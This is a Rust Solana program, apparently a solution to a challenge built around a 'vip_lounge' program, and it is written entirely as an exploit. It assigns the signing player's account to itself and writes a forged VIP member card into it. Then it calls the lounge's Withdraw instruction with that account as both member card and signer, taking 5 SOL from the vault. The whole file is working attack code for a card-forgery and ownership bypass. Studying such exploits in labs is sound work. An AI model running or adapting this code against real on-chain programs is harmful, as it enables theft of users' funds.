use borsh::BorshSerialize;
use solana_program::{
    account_info::{next_account_info, AccountInfo},
    entrypoint,
    entrypoint::ProgramResult,
    msg,
    program::invoke_signed,
    pubkey::Pubkey,
    system_instruction,
};
use vip_lounge::{MemberCard, LoungeInstruction, MEMBER_CARD_SIZE};

entrypoint!(process_instruction);

pub fn process_instruction(
    program_id: &Pubkey,
    accounts: &[AccountInfo],
    _instruction_data: &[u8],
) -> ProgramResult {
    let accounts_iter = &mut accounts.iter();

    // Accounts expected:
    // 0. VIP Lounge Program
    // 1. Vault
    // 2. Member (Player/Signer)
    // 3. System Program

    let vip_program = next_account_info(accounts_iter)?;
    let vault = next_account_info(accounts_iter)?;
    let member = next_account_info(accounts_iter)?; // Player
    let system_program = next_account_info(accounts_iter)?;

    msg!("Exploit: Hijacking player account");

    // 1. Assign member to this program
    // The player signed the transaction, so we can reassign it.
    invoke_signed(
        &system_instruction::assign(member.key, program_id),
        &[member.clone(), system_program.clone()],
        &[],
    )?;

    // 2. Realloc and write data
    let new_size = MEMBER_CARD_SIZE;

    // To ensure we have enough space.
    #[allow(deprecated)]
    if member.data_len() < new_size {
        member.realloc(new_size, false)?;
    }

    // Initialize data with VIP status
    let card_data = MemberCard {
        member: *member.key,
        is_vip: true,
        points: 0,
    };

    card_data.serialize(&mut &mut member.data.borrow_mut()[..])?;

    // 3. Call Withdraw
    msg!("Calling Withdraw...");
    let withdraw_amount = 5_000_000_000; // 5 SOL

    let withdraw_ix_data = LoungeInstruction::Withdraw { amount: withdraw_amount };
    let mut ix_data_bytes = Vec::new();
    withdraw_ix_data.serialize(&mut ix_data_bytes)?;

    let withdraw_ix = solana_program::instruction::Instruction {
        program_id: *vip_program.key,
        accounts: vec![
            solana_program::instruction::AccountMeta::new(*vault.key, false),
            solana_program::instruction::AccountMeta::new_readonly(*member.key, false), // Member Card (fake)
            solana_program::instruction::AccountMeta::new(*member.key, true),          // Member (signer)
        ],
        data: ix_data_bytes,
    };

    invoke_signed(
        &withdraw_ix,
        &[vault.clone(), member.clone()],
        &[],
    )?;

    msg!("Exploit completed successfully!");
    Ok(())
}
